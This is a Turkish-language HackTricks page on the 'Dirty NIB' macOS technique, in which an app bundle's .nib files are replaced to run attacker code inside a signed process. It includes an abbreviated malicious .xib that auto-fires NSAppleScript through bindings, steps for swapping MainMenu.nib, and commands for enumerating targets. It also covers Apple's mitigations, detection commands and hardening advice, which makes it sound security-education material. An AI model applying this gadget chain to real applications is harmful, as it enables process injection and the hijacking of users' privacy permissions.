# <span class="translation-source-anchor" id="macos-dirty-nib"></span>macOS Kirli NIB

{{#include ../../../banners/hacktricks-training.md}}

Dirty NIB, imzalı bir macOS uygulama paketindeki Interface Builder dosyalarının (.xib/.nib) kötüye kullanılarak saldırganın kontrolündeki mantığın hedef süreç içinde yürütülmesi ve böylece o sürecin yetkileriyle TCC izinlerinin devralınmasıdır. Bu teknik ilk olarak xpn (MDSec) tarafından belgelendi; daha sonra Sector7 tarafından genelleştirilip önemli ölçüde genişletildi. Sector7 ayrıca macOS 13 Ventura ve macOS 14 Sonoma'daki Apple azaltımlarını da ele aldı.<sup>[[1]](#references)[[2]](#references)</sup> Arka plan bilgisi ve ayrıntılı incelemeler için sondaki kaynaklara bakın.

> Özet
> • macOS 13 Ventura öncesinde: Bir uygulama paketinin MainMenu.nib dosyasını (veya başlangıçta yüklenen başka bir nib dosyasını) değiştirmek, güvenilir biçimde süreç enjeksiyonu ve çoğu zaman ayrıcalık yükseltmesi sağlayabiliyordu.  
> • macOS 13'ten (Ventura) itibaren ve macOS 14'te (Sonoma) geliştirilen şu önlemler: ilk çalıştırmada derin doğrulama, paket koruması, Launch Constraints ve yeni TCC “Uygulama Yönetimi” izni, ilgisiz uygulamaların başlatma sonrasında nib dosyalarını kurcalamasını büyük ölçüde engeller. Saldırılar niş durumlarda hâlâ mümkün olabilir (ör. aynı geliştiricinin kendi uygulamalarını değiştiren araçları veya kullanıcı tarafından Uygulama Yönetimi/Tam Disk Erişimi izni verilmiş terminaller).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>NIB/XIB dosyaları nedir?

Nib (NeXT Interface Builder'ın kısaltması) dosyaları, AppKit uygulamalarının kullandığı serileştirilmiş kullanıcı arayüzü nesne grafikleridir. Modern Xcode, düzenlenebilir XML .xib dosyalarını derleme sırasında .nib biçimine dönüştürür. Tipik bir uygulama, ana kullanıcı arayüzünü `NSApplicationMain()` aracılığıyla yükler. Bu işlev, uygulamanın Info.plist dosyasındaki `NSMainNibFile` anahtarını okur ve nesne grafiğini çalışma zamanında örnekler.

Saldırıyı mümkün kılan önemli noktalar:
- NIB yükleme, NSSecureCoding protokolüne uymalarını gerektirmeden rastgele Objective‑C sınıflarını örnekler (Apple'ın nib yükleyicisi, `init`/`initWithFrame:` mevcut değilse `initWithCoder:` yerine bunlara başvurur).
- Cocoa Bindings, nib örneklenirken yöntemleri çağırmak için kötüye kullanılabilir; buna kullanıcı etkileşimi gerektirmeyen zincirleme çağrılar da dahildir.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Dirty NIB enjeksiyon süreci (saldırganın bakış açısından)

Ventura öncesindeki klasik akış:
1) Kötü amaçlı bir .xib oluşturun
- Bir `NSAppleScript` nesnesi (veya `NSTask` gibi başka “gadget” sınıfları) ekleyin.
- Yükü (ör. AppleScript veya komut bağımsız değişkenleri) başlığında bulunduran bir `NSTextField` ekleyin.
- Bağlamalar aracılığıyla hedef nesnedeki yöntemleri çağıracak şekilde bağlanan bir veya daha fazla `NSMenuItem` nesnesi ekleyin.

2) Kullanıcı tıklaması olmadan otomatik tetikleme
- Bir menü öğesinin hedefini/seçicisini ayarlamak için bağlamaları kullanın, ardından nib yüklenirken eylemin otomatik olarak tetiklenmesi için özel `_corePerformAction` yöntemini çağırın. Böylece kullanıcının bir düğmeye tıklaması gerekmez.

Bir .xib içindeki otomatik tetikleme zincirinin basit bir örneği (anlaşılırlık için kısaltılmıştır):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Bu, nib yüklendiğinde hedef süreçte rastgele AppleScript kodunun yürütülmesini sağlar.<sup>[[1]](#references)</sup> Gelişmiş zincirler şunları yapabilir:
- İsteğe bağlı AppKit sınıflarını (ör. `NSTask`) örnekleyin ve `-launch` gibi sıfır bağımsız değişkenli yöntemleri çağırın.
- Yukarıdaki bağlama numarasıyla nesne bağımsız değişkenleri kullanarak isteğe bağlı seçicileri çağırın.
- Objective-C'ye köprü kurmak ve hatta seçili C API'lerini çağırmak için AppleScriptObjC.framework'ü yükleyin.
- Hâlâ Python.framework içeren eski sistemlerde Python'a köprü kurun, ardından isteğe bağlı C işlevlerini çağırmak için `ctypes` kullanın (Sector7'nin araştırması).<sup>[[2]](#references)</sup>

3) Uygulamanın nib dosyasını değiştirin
- target.app dosyasını yazılabilir bir konuma kopyalayın, örneğin `Contents/Resources/MainMenu.nib` dosyasını kötü amaçlı nib dosyasıyla değiştirin ve target.app uygulamasını çalıştırın. Ventura öncesinde, Gatekeeper değerlendirmesi bir kez yapıldıktan sonra sonraki başlatmalarda yalnızca yüzeysel imza denetimleri yapılırdı; bu nedenle yürütülebilir olmayan kaynaklar (.nib gibi) yeniden doğrulanmazdı.

Görünür bir test için örnek AppleScript yükü:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Modern macOS korumaları (Ventura/Monterey/Sonoma/Sequoia)

Apple, modern macOS'ta Dirty NIB'nin uygulanabilirliğini önemli ölçüde azaltan çeşitli sistem çapında azaltımlar uyguladı:<sup>[[2]](#references)</sup>
- İlk çalıştırmada derin doğrulama ve paket koruması (macOS 13 Ventura)
  - Herhangi bir uygulama ilk kez çalıştırıldığında (karantinaya alınmış olsun ya da olmasın), derin imza denetimi tüm paket kaynaklarını kapsar. Bundan sonra paket korumalı hâle gelir: içeriğini yalnızca aynı geliştiriciden gelen uygulamalar (veya uygulama tarafından açıkça izin verilenler) değiştirebilir. Diğer uygulamaların başka bir uygulamanın paketine yazabilmesi için yeni TCC “Uygulama Yönetimi” izni gerekir.
- Başlatma Kısıtlamaları (macOS 13 Ventura)
  - Sistemle birlikte gelen Apple uygulamaları başka bir konuma kopyalanıp başlatılamaz; bu, işletim sistemi uygulamaları için “/tmp'ye kopyala, yamala, çalıştır” yaklaşımını geçersiz kılar.
- macOS 14 Sonoma'daki iyileştirmeler
  - Apple, Uygulama Yönetimi'ni güçlendirdi ve Sector7'nin belirttiği bilinen atlatma yöntemlerini (ör. CVE‑2023‑40450) giderdi. Python.framework daha önce kaldırılmıştı (macOS 12.3); bu da bazı ayrıcalık yükseltme zincirlerini bozdu.
- Gatekeeper/Karantina değişiklikleri
  - Gatekeeper, kaynak bilgisi ve bu tekniği etkileyen değerlendirme değişiklikleri hakkında daha geniş bir açıklama için aşağıda başvurulan sayfaya bakın.

> Pratik sonuç
> • Ventura ve sonraki sürümlerde, sürecinizde Uygulama Yönetimi izni yoksa veya hedefle aynı Team ID ile imzalanmamışsa (ör. geliştirici araçları) genellikle üçüncü taraf bir uygulamanın .nib dosyasını değiştiremezsiniz.  
> • Kabuklara/terminal uygulamalarına Uygulama Yönetimi veya Tam Disk Erişimi vermek, söz konusu terminalin bağlamında kod çalıştırabilen her şey için bu saldırı yüzeyini fiilen yeniden açar.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Başlatma Kısıtlamalarını ele alma

Başlatma Kısıtlamaları, Ventura'dan itibaren birçok Apple uygulamasının varsayılan olmayan konumlardan çalıştırılmasını engeller. Apple uygulamasını geçici bir dizine kopyalamak, `MainMenu.nib` dosyasını değiştirmek ve uygulamayı başlatmak gibi Ventura öncesi iş akışlarına güveniyorsanız, >= 13.0 sürümünde bunun başarısız olmasını bekleyin.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Hedefleri ve nib dosyalarını listeleme (araştırma/eski sistemler için yararlı)

- Arayüzü nib tabanlı olan uygulamaları bulun:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Bir paket içindeki aday nib kaynaklarını bulun:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Kod imzalarını derinlemesine doğrulayın (kaynakları kurcalayıp yeniden imzalamadıysanız doğrulama başarısız olur):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Not: Modern macOS'te uygun yetkilendirme olmadan başka bir uygulamanın paketine yazmaya çalıştığınızda paket koruması/TCC de bunu engeller.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Tespit ve DFIR ipuçları

- Paket kaynaklarında dosya bütünlüğü izleme
  - Yüklü uygulamalardaki `Contents/Resources/*.nib` ve diğer yürütülebilir olmayan kaynakların mtime/ctime değişikliklerini izleyin.
- Birleşik günlükler ve süreç davranışları
  - GUI uygulamalarında beklenmedik AppleScript yürütülmesini ve AppleScriptObjC ya da Python.framework yükleyen süreçleri izleyin. Örnek:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Proaktif değerlendirmeler
  - Kaynakların bütünlüğünü koruduğundan emin olmak için kritik uygulamalarda düzenli olarak `codesign --verify --deep` komutunu çalıştırın.
- Yetki bağlamı
  - TCC kapsamında “Uygulama Yönetimi” veya Tam Disk Erişimi olan kullanıcıları/süreçleri denetleyin (özellikle terminalleri ve yönetim aracılarını). Bunları genel amaçlı kabuklardan kaldırmak, Dirty NIB tarzı kurcalamayı yeniden etkinleştirmeyi kolaylaştıran yolu kapatır.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Savunma amaçlı güçlendirme (geliştiriciler ve savunma ekipleri)

- Programatik arayüzleri tercih edin veya nib'lerden örneklenen öğeleri sınırlandırın. Nib grafiklerine güçlü sınıfları (ör. `NSTask`) dahil etmekten ve keyfî nesnelerde seçicileri dolaylı olarak çağıran bağlamalardan kaçının.
- Kitaplık Doğrulaması (modern uygulamalarda zaten standarttır) ile güçlendirilmiş çalışma zamanını benimseyin. Bu, nib enjeksiyonunu tek başına durdurmasa da yerel kod yüklemeyi kolaylaştıran yöntemleri engeller ve saldırganları yalnızca betik tabanlı yüklerle sınırlar.
- Genel amaçlı araçlarda geniş kapsamlı Uygulama Yönetimi izinleri istemeyin veya bunlara dayanmayın. MDM Uygulama Yönetimi gerektiriyorsa bu bağlamı kullanıcı tarafından başlatılan kabuklardan ayırın.
- Uygulama paketinizin bütünlüğünü düzenli olarak doğrulayın ve güncelleme mekanizmalarınızın paket kaynaklarını kendi kendine onarmasını sağlayın.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>HackTricks'te ilgili okumalar

Bu tekniği etkileyen Gatekeeper, karantina ve kaynak bilgisi değişiklikleri hakkında daha fazla bilgi edinin:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [xpn – DirtyNIB (Pages örneğini içeren orijinal yazı)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Süreç enjeksiyonunu görünür kılmak: nib dosyalarını kullanarak tüm macOS uygulamalarından yararlanma (5 Nisan 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
